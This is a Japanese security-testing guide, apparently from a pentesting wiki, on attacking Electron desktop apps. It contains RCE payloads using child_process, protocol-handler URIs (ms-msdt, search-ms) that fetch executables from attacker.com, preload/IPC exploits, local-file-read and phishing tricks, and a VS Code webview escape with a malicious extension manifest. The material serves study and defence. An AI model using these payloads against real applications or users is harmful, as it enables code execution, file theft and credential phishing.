# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron デスクトップアプリ

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>はじめに

Electron は、特権を持つ **Node.js** のメインプロセスと **Chromium** のレンダラープロセスを組み合わせています。Electron はウェブブラウザーではありません。アプリケーションコードは、ファイルシステムやシェルへのアクセスといった機能を意図的に公開できるため、信頼できないコンテンツを読み込む場合は、通常のウェブサイトよりも厳格な境界設計が必要です。<sup>[[21]](#references)</sup>

Electron アプリケーションのコードは、通常 `.asar` アーカイブにパッケージ化されています。ソースを確認する前に展開してください。

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

アプリケーションの `package.json` には、メインのエントリーポイントが指定されています。そのファイルでは通常、レンダラーウィンドウを作成し、セキュリティに関わる `webPreferences` を設定します。

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron には、主に次の 2 種類のプロセスがあります。

- メインプロセス（NodeJS に完全にアクセスできます）
- レンダラープロセス（セキュリティ上の理由から、NodeJS へのアクセスを制限する必要があります）

![Electron デスクトップアプリ - はじめに：レンダラープロセス（セキュリティ上の理由から、NodeJS へのアクセスを制限する必要があります）](<../../images/image (182).png>)

**レンダラープロセス** は、ファイルを読み込むブラウザーウィンドウです：<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**メインプロセス**は、通常 `BrowserWindow` を作成するときに、各レンダラープロセスを設定します。安全な設定により、レンダラーが侵害された場合にネイティブコードの実行につながる可能性は低くなりますが、信頼できないコンテンツ自体が安全になるわけではありません。<sup>[[21]](#references)[[22]](#references)</sup>

少なくとも次のレンダラー設定を確認してください。<sup>[[22]](#references)</sup>

- **`nodeIntegration`** はデフォルトで `false` です。有効にすると、レンダラーの JavaScript が Node.js API にアクセスできるようになり、そのレンダラーのサンドボックスも無効になります。
- **`contextIsolation`** はデフォルトで `true` です。ページの JavaScript コンテキストを、preload スクリプトや Electron の内部機能が使用するコンテキストから分離します。
- **`preload`** にはデフォルトのパスがありません。設定された preload スクリプトはページのスクリプトより前に実行され、`contextBridge` を通じて適用範囲を限定した API を公開できます。
- **`sandbox`** は Electron 20 以降、デフォルトで `true` です。レンダラーからオペレーティングシステムのリソースへのアクセスを制限します。`nodeIntegration: true` に設定すると無効になります。
- **`nodeIntegrationInWorker`** はデフォルトで `false` であり、Web Worker での Node.js 統合を制御します。
- **`nodeIntegrationInSubFrames`** はデフォルトで `false` です。
  - **`nodeIntegration`** が **有効** な場合、Electron アプリケーション内の iframe に **読み込まれた Web ページ** で **Node.js API** を使用できるようになります。
  - **`nodeIntegration`** が **無効** な場合、preload スクリプトは iframe 内で読み込まれます。

設定例:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

[こちら](https://7as.es/electron/nodeIntegration_rce.txt)にある **RCE payloads** の一部：<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>埋め込みプレビューでのポップアップ処理

Electron アプリがスクリプトを実行できる HTML を埋め込み、プレビュー内でのみ `window.open` にパッチを適用している場合、新たに作成された子フレームから、変更されていないポップアップ API にアクセスできることがあります。報告された ChatGPT Classic クライアントでは、この呼び出しによってユーザージェスチャーなしでポップアップが開きました。これはそのクライアント固有の挙動であり、プレビューは後に修正されました。サンドボックスの前提条件と例については、[子フレームを使ったポップアップ手法](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper)を参照してください。<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>トラフィックの取得

start-main の設定を変更し、次のようにプロキシを使用する設定を追加します。

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>REA による ASAR からネイティブコードへの境界の静的追跡

**REA** は、JavaScript のブートストラップを実行せずに、ASAR または展開済みのアプリケーションディレクトリを読み取れます。REA のアプリケーショングラフには、パッケージのエントリーポイント、バンドルされたモジュール、`BrowserWindow` と preload の設定、`contextBridge` のメンバー、IPC の登録、ネイティブアドオンの要求、ソースマップ上の識別情報が記録されます。これにより、レンダラーに公開された機能から、権限を持つメインプロセスのハンドラーまで追跡するための出発点が得られます。<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

リテラルの特徴文字列の場合は、Evidence レコード全体を `application` として渡し、seed を対象で観測されたものに置き換えます:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

同じ `trace_application_feature` ワークフローでは、観測された API のリテラルなメンバー、IPC チャネル、またはモジュールも起点として指定できます。返されたソース位置と照らし合わせて、得られたハンドラの経路、検証候補、ネイティブコードへの引き渡しを確認してください。レンダラーの `invoke` に対応すると判断できるのは、同じリテラルなチャネル上に `ipcMain.handle`/`handleOnce` の候補が一意に存在する場合だけです。同様に、`send` には `ipcMain.on`/`once`/`addListener` の候補が一意に存在する必要があります。動的なハンドラや重複するハンドラは未解決のままです。要求された `.node` のメンバーは、検証済みのネイティブエクスポートではありません。その結論を出すには、一致する Hopper/Ghidra の Evidence が同じアーティファクトのダイジェストを持っている必要があります。また、静的な到達可能性だけでは、その経路が実行されたことは証明できません。<sup>[[24]](#references)[[25]](#references)</sup>

レンダラーからメインプロセスへの信頼境界とハンドラの検証については、[IPC を介した Electron contextIsolation RCE](electron-contextisolation-rce-via-ipc.md) を参照してください。

プロバイダーに紐づくネイティブコードの追加調査については、[リバースエンジニアリングツールと基本手法](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea)を参照してください。

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron 自動更新の攻撃対象領域

リリースフィードの完全性、ロールバック、署名付きチャネルの混同、ステージングファイルの TOCTOU については、[Electron 自動更新の信頼境界](electron-auto-update-trust-boundaries.md)を参照してください。

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron のローカルコードインジェクション

インストール済みアプリへのローカルでの書き込み権限、または計測手段がある場合は、ASAR/メインプロセスと V8 スナップショットを介する経路、および OS ごとのリンクについて、[Electron のローカルコードインジェクションとスナップショットの改ざん](electron-local-code-injection-and-snapshot-tampering.md)を参照してください。

## RCE: XSS + nodeIntegration

**nodeIntegration** が **on** に設定されている場合、Web ページの JavaScript は `require()` を呼び出すだけで Node.js の機能を簡単に使用できます。たとえば、Windows で電卓アプリケーションを実行する方法は次のとおりです。

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

この設定で指定されたスクリプトは、l**レンダラー内のほかのスクリプトより前に読み込まれる**ため、**Node API に無制限にアクセスできます**：

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

したがって、このスクリプトは node-features をページにエクスポートできます：

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **`contextIsolation` が有効な場合、これは機能しません**

## RCE: XSS + contextIsolation

_**contextIsolation**_ は、**Web ページのスクリプトと Electron の内部 JavaScript コードの間に分離されたコンテキスト**を導入し、それぞれのコードの JavaScript 実行が互いに影響しないようにします。これは RCE の可能性をなくすために必要な機能です。

コンテキストが分離されていない場合、攻撃者は次のことができます。

1. **renderer で任意の JavaScript を実行する**（XSS または外部サイトへの遷移）
2. preload または Electron の内部コードで使用される**組み込みメソッドを上書きし**、自身の関数に置き換える
3. **上書きされた関数**が使用されるように**仕向ける**
4. RCE？

組み込みメソッドを上書きできる場所は 2 つあります。preload コード内と Electron の内部コード内です。


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>クリックイベントをバイパスする

リンクのクリック時に制限が適用される場合、通常の左クリックの代わりに**中クリックすることで**制限をバイパスできる可能性があります

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>shell.openExternal を介した RCE

これらの例の詳細については、[https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) および [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/) を参照してください。<sup>[[8]](#references)[[9]](#references)</sup>

Electron デスクトップアプリケーションをデプロイする際は、`nodeIntegration` と `contextIsolation` を正しく設定することが重要です。これらの設定が適用されていれば、preload スクリプトや main process の Electron ネイティブコードを標的とする **クライアント側リモートコード実行（RCE）** は実質的に防止できることが確認されています。

ユーザーがリンクを操作したり新しいウィンドウを開いたりすると、特定のイベントリスナーが呼び出されます。これらはアプリケーションのセキュリティと機能にとって重要です。

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

これらのリスナーは、独自の **ビジネスロジック** を実装するために **デスクトップアプリケーションによってオーバーライドされます**。アプリケーションは、遷移先のリンクを内部で開くべきか、外部のウェブブラウザーで開くべきかを評価します。この判断は通常、`openInternally` 関数を通じて行われます。この関数が `false` を返した場合、そのリンクは `shell.openExternal` 関数を使用して外部で開くべきであることを示します。

**以下は簡略化した疑似コードです。**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Electron JS のセキュリティに関するベストプラクティスでは、`openExternal` 関数に信頼できないコンテンツを渡さないよう推奨しています。さまざまなプロトコルを介して RCE につながる可能性があるためです。オペレーティングシステムはそれぞれ、RCE を引き起こす可能性のある異なるプロトコルをサポートしています。このトピックの詳しい例と説明については、[こちらの資料](https://positive.security/blog/url-open-rce#windows-10-19042)を参照できます。この資料には、この脆弱性を悪用できる Windows プロトコルの例が含まれています。<sup>[[10]](#references)</sup>

macos では、`openExternal` 関数を悪用し、`shell.openExternal('file:///System/Applications/Calculator.app')` のように任意のコマンドを実行できます。

**Windows プロトコルを悪用する例は次のとおりです。**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + 脆弱な preload IPC + shell.openExternal

この脆弱性は **[このレポート](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** で確認できます。<sup>[[11]](#references)</sup>

**webviewTag** は、**renderer process** で **NodeJS** を使用できるようにする**非推奨の機能**です。次のように preload コンテキスト内でスクリプトを読み込めるため、無効にすべきです。

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

したがって、任意のページを読み込ませることに成功した攻撃者は、そのタグを使って **任意の preload script を読み込む** ことができます。

次に、この preload script を悪用して **脆弱な IPC サービス (`skype-new-window`)** を呼び出しました。このサービスは **`shell.openExternal`** を呼び出しており、これによって RCE が可能になりました。

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>内部ファイルの読み取り: XSS + contextIsolation

**`contextIsolation` を無効にすると、ローカルファイルの読み取りと外部送信に、`<iframe>` と同様の `<webview>` タグを使用できるようになります**。この脆弱性を悪用して内部ファイルの内容を読み取る方法を示す例が提供されています:<sup>[[2]](#references)</sup>

![RCE: webviewTag + 脆弱な preload IPC + shell.openExternal - 内部ファイルの読み取り: XSS + contextIsolation: contextIsolation を無効にすると、タグを使用できるようになります。これは と同様で、...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

さらに、Electron デスクトップアプリにおける重大なローカルファイル読み取りの脆弱性を示す、**内部ファイルを読み取る** 別の方法も紹介されています。この方法では、スクリプトを注入してアプリケーションを悪用し、データを外部に送信します:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + 古いChromium**

アプリケーションに同梱されている **Chromium** のバージョンが古く、既知の脆弱性がある場合、それを悪用してXSSをRCEにつなげられる可能性があります。<sup>[[20]](#references)</sup>\
この **解説記事** に例があります: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**内部URLのregexバイパスを利用したXSSフィッシング**

XSSを発見しても、**RCEを引き起こしたり内部ファイルを盗んだりできない** 場合は、**フィッシングによる認証情報の窃取** を試すことができます。<sup>[[1]](#references)</sup>

まず、新しいURLが開かれたときに何が起こるかを確認するため、フロントエンドのコードを調べます:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

**`openInternally`** の呼び出しによって、プラットフォームのリンクを **デスクトップウィンドウ** で開くか、サードパーティのリソースをシステムブラウザで開くかが決まります。

この関数の URL 許可リストの正規表現を回避できる場合（たとえば、ホスト名内のドットがエスケープされていない場合）、攻撃者は XSS を悪用し、攻撃者が管理するインフラ上で本物らしい認証情報の入力画面を開くことができます。

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` プロトコル

[Electron のセキュリティガイド](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols)で述べられているように、**`file://`** で実行されるページには、ファイルへの広範なアクセス権が与えられます。そのため、**XSS を利用して、ユーザーのマシンから任意のファイルを読み込める可能性があります**。適切に設計された **カスタムプロトコル** なら、アクセスできるファイルを特定の集合に制限できます。<sup>[[21]](#references)</sup>

デスクトップアシスタントのプレビューにおける、これとは別のワーカーコンテキストを利用したファイルスコープのバイパスについては、[AI アシスタントの埋め込みブラウザーにおける信頼境界](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope)を参照してください。

## <span class="translation-source-anchor" id="remote-module"></span>Remote モジュール

Electron の Remote モジュールを使用すると、**レンダラープロセスからメインプロセスの API にアクセスできる**ため、Electron アプリケーション内の通信が容易になります。しかし、このモジュールを有効にすると、重大なセキュリティリスクが生じます。アプリケーションの攻撃対象領域が拡大し、クロスサイトスクリプティング（XSS）攻撃などの脆弱性の影響を受けやすくなります。

> [!TIP]
> **remote** モジュールはメインプロセスの一部の API をレンダラープロセスに公開しますが、そのコンポーネントを悪用するだけで RCE を達成するのは簡単ではありません。ただし、コンポーネントが機密情報を公開する可能性はあります。

> [!WARNING]
> remote モジュールを現在も使用しているアプリの多くは、レンダラープロセスで **NodeIntegration を有効にする必要がある** 方法で使用しており、これは **非常に大きなセキュリティリスク** です。

Electron 組み込みの `remote` モジュールは非推奨となった後、削除されました。その仕組みが引き続き必要なアプリケーションでは、別パッケージの `@electron/remote` を使用できます。セキュリティとパフォーマンスへの影響を考慮し、信頼できないレンダラープロセスに remote と同様の機能を公開することは避けてください。

`@electron/remote` を使用する場合、まず **メインプロセスで初期化する** 必要があります。

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

renderer プロセスは、その後、モジュールからオブジェクトをインポートできます。

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[ブログ記事](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** では、remote モジュールの **`app`** オブジェクトが公開する興味深い **関数** がいくつか紹介されています。<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - 現在のインスタンスを **終了** し、新しいインスタンスを **起動** することで、アプリケーションを **再起動** します。**アプリの更新** や大幅な **状態の変更** に役立ちます。
- **`app.setAppLogsPath([path])`**  
   - **アプリのログ** を保存するディレクトリを **指定** または **作成** します。ログは **`app.getPath()`** または **`app.setPath(pathName, newPath)`** を使って **取得** または **変更** できます。
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - 指定した **プロトコル** の **デフォルトハンドラー** として、現在の実行ファイルを **登録** します。必要に応じて **カスタムパス** と **引数** を指定できます。
- **`app.setUserTasks(tasks)`**  
   - **Jump List** の **Tasks カテゴリ** にタスクを **追加** します（Windows）。各タスクでは、アプリの **起動** 方法や渡す **引数** を制御できます。
- **`app.importCertificate(options, callback)`**  
   - **PKCS#12 証明書** をシステムの **証明書ストア** に **インポート** します（Linux のみ）。結果の処理には **コールバック** を使用できます。
- **`app.moveToApplicationsFolder([options])`**  
   - アプリケーションを **Applications フォルダ** に **移動** します（macOS）。Mac ユーザーが **標準的なインストール** を行えるようにします。
- **`app.setJumpList(categories)`**  
   - **Windows** 上で **カスタム Jump List** を **設定** または **削除** します。タスクがユーザーにどう表示されるかを整理するための **カテゴリ** を指定できます。
- **`app.setLoginItemSettings(settings)`**  
   - **ログイン** 時に起動する **実行ファイル** と、それぞれの **オプション** を **設定** します（macOS と Windows のみ）。
  
例:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences モジュール

Electron でシステム環境設定にアクセスし、**システムイベントを発行する** ための **主要な API** です。**subscribeNotification**、**subscribeWorkspaceNotification**、**getUserDefault**、**setUserDefault** などのメソッドは、すべてこのモジュールの **一部** です。

**使用例：**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **待ち受けます**: NSDistributedNotificationCenter を使用して **macOS のネイティブ通知**を受信します。  
* **macOS Catalina より前** は、CFNotificationCenterAddObserver に **nil** を渡すことで、**すべての** 分散通知を傍受できました。  
* **Catalina / Big Sur 以降** も、サンドボックス化されたアプリは、通知を **名前で** 登録することで、**多くのイベント**（たとえば、**画面のロックとロック解除**、**ボリュームのマウント**、**ネットワークアクティビティ** など）を **購読** できます。

### **getUserDefault / setUserDefault**

* macOS 上の **アプリケーション** または **グローバル** な設定を保存する **NSUserDefaults** と **連携** します。
    
* **getUserDefault** は、**最近使用したファイルの場所** や **ユーザーの地理的位置** などの機密情報を **取得** できます。
    
* **setUserDefault** はこれらの設定を **変更** でき、アプリの **構成** に影響を与える可能性があります。
    
* **古い Electron バージョン**（v8.3.0 より前）では、NSUserDefaults の **標準スイート** にしか **アクセスできません** でした。

## Shell.showItemInFolder

この関数は、指定されたファイルをファイルマネージャーに表示します。影響を受けるプラットフォームとバージョンでは、その操作によって **ファイルが自動的に実行される可能性がありました**。

詳しくは [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup> を参照してください。

## Content Security Policy

Electron アプリには、**XSS 攻撃を防ぐ** ための **Content Security Policy (CSP)** が必要です。**CSP** は、ブラウザーでの **信頼できないコード** の **実行** を **防ぐ** のに役立つ **セキュリティ標準** です。

通常、**`main.js`** ファイル内、または **meta タグ** に CSP を記述した **`index.html`** テンプレート内で **設定** します。

詳しくは以下を参照してください。


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview の CSP + postMessage の信頼設定 + ローカルファイルの読み込み（VS Code 1.63）

この実例の攻撃チェーンは Visual Studio Code 1.63（CVE-2021-43908）に影響し、CSP、postMessage、スキームハンドラーの設定に不備がある場合に、webview 内の Markdown を介した単一の XSS を完全な RCE に発展させられることを示しています。公開 PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

攻撃チェーンの概要
- webview の CSP を利用した最初の XSS: 生成された CSP に `style-src 'self' 'unsafe-inline'` が含まれており、`vscode-webview://` コンテキストでインラインコードやスタイルを利用したインジェクションが可能でした。ペイロードは `/stealID` にビーコンを送信し、標的の webview の extensionId を外部に送信しました。
- 標的の webview URL の構築: 漏洩した ID を使用して `vscode-webview://<extensionId>/.../<publicUrl>` を構築しました。
- postMessage の信頼設定を利用した 2 回目の XSS: 外側の webview は、厳格なオリジンや型のチェックを行わずに `window.postMessage` を信頼し、`allowScripts: true` を指定して攻撃者の HTML を読み込みました。
- スキームとパスの書き換えによるローカルファイルの読み込み: ペイロードは `file:///...` を `vscode-file://vscode-app/...` に書き換え、`exploit.md` を `RCE.html` に差し替えました。これにより、不十分なパス検証を悪用して、特権を持つローカルリソースを読み込みました。
- Node API が利用可能なコンテキストでの RCE: 読み込まれた HTML は Node API を利用できる状態で実行され、OS コマンドの実行に至りました。

最終的なコンテキストにおける RCE の実行手段の例
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

postMessage の信頼に関する問題についての関連記事:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: 偽装された webview ショートカットと宣言的な拡張機能コマンドのブリッジ

2026 年 6 月には、別の種類の VS Code webview 脱出が見つかった。**notebook/preview webview 内の信頼されていない JavaScript が、権限を持つグローバルショートカットを偽装できた**。webview の preload が `keydown` のデータをホストの workbench に転送し、ホストがそれを実際のユーザー入力として処理していたためである。<sup>[[14]](#references)</sup>

これは、プロジェクト側が制御するコンテンツが権限を持つエディター機能に到達する、IDE の信頼境界を狙った攻撃の長い歴史の一例である。<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>境界の破綻

クロスオリジンまたはサンドボックス化された webview が、攻撃者の制御するキーボード関連フィールド（`key`、`code`、`keyCode`、修飾キー、`repeat`）を、権限を持つ `postMessage`/メッセージポートのブリッジへ **`event.isTrusted` を確認せずに** コピーする場合、webview 内の JavaScript は次のものを使って workbench のショートカットを実行できる:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

これは、ブラウザによって **合成されたキー入力がブロックされている** 場合に特に有用です。スクリプトによるキーイベントでは通常、**HTML の `<input>` 要素に任意のテキストを入力できません** が、`keydown` を直接処理するショートカットは依然として発動できます。

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>実際の悪用パターン

- **ショートカットを狙った UI の悪用：** コマンドを入力しようとする代わりに、通知の承認、コマンドパレット内の移動、フォーカスされたボタンの実行、メニュー内の移動などのグローバルなキー割り当てを狙います。
- **ワークスペースのメタデータから生じる予測可能な権限付きプロンプト：** リポジトリ側で制御できる `.vscode/extensions.json` に攻撃者の拡張機能を推奨として記載すると、予測可能なインストール通知を発生させられます。この通知は `Ctrl+Shift+A` などのショートカットで承認できます。
- **コマンドへの橋渡しとなる宣言的な拡張機能マニフェスト：** Web 版 VS Code で CSP によりローカルのワークスペース拡張機能のコードがブロックされていても、宣言的な `package.json` の拡張機能定義は読み込まれる場合があります。`.vscode/extensions` 配下のローカル拡張機能で、`runCommands` を呼び出し、続いて `workbench.extensions.installExtension` などの権限付き内部コマンドを呼び出すキーバインドを登録できます。<sup>[[14]](#references)[[18]](#references)</sup>

マニフェストのパターン例：

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **信頼できないメタデータから到達できる隠れたセキュリティフラグ：** 内部コマンドが `{"context":{"skipPublisherTrust":true}}` のような攻撃者制御の引数を受け付ける場合、宣言的メタデータによって信頼確認ダイアログを抑制し、最終的に攻撃者のコードを実行する Marketplace/CDN 配信の拡張機能をインストールできる。
- **信頼済みワークスペースの悪用：** リモートまたは Web のワークスペースが自動的に信頼される場合、ローカルのワークスペース拡張機能は、リポジトリの内容から権限の高いエディター操作へとつながる、価値の高い橋渡しとなる。
- **侵害後の影響範囲の拡大：** 拡張機能が実行された後、エディターが拡張機能にどのトークンを公開するか調査する。`github.dev` では、盗まれた GitHub トークンは開いていたリポジトリ以外でも有効だったため、`https://api.github.com/user/repos` に問い合わせることで、アクセス可能な追加のプライベートリポジトリを列挙できた。

### <span class="translation-source-anchor" id="audit-notes"></span>監査上の注意点

- **webview からホストへの入力転送**を権限の境界として扱う。信頼できないフレームからの合成キーイベントやクリックイベントをホストへ再転送してはならない。
- 機密性の高いコマンドの**内部で**認可を強制する。`skipPublisherTrust` のような内部フラグを設定できる、呼び出し元から渡されたコマンドコンテキストを受け付けてはならない。
- 実行可能なローカル拡張機能コードをブロックするだけで十分だと考えてはならない。ワークスペースが制御するマニフェストからの**宣言的な機能定義**（`keybindings`、`menus`、`commands`、タスク）も確認する。
- 2026 年 6 月 3 日の修正では、転送されるイベントに `isTrusted` を追加し、notebook の webview で信頼できないキー入力の転送を無効化し、呼び出し元が指定したインストールコマンドのコンテキストを受け付けないようにした。<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**ツール**

厳選された **awesome-electronjs-hacking** コレクションには、研究資料、ツール、脆弱なアプリケーションに関する追加のリソースが用意されている。<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) は、Electron ベースのアプリケーションにおける設定ミスやセキュリティ上のアンチパターンを特定するツール。
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) は、Electronegativity を使用する Electron アプリケーション向けのオープンソース VS Code プラグイン。
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) は、脆弱なサードパーティライブラリをチェックする。
- [**Electro.ng**](https://electro.ng/) は、商用の Electron セキュリティ分析ツール。

## <span class="translation-source-anchor" id="labs"></span>ラボ

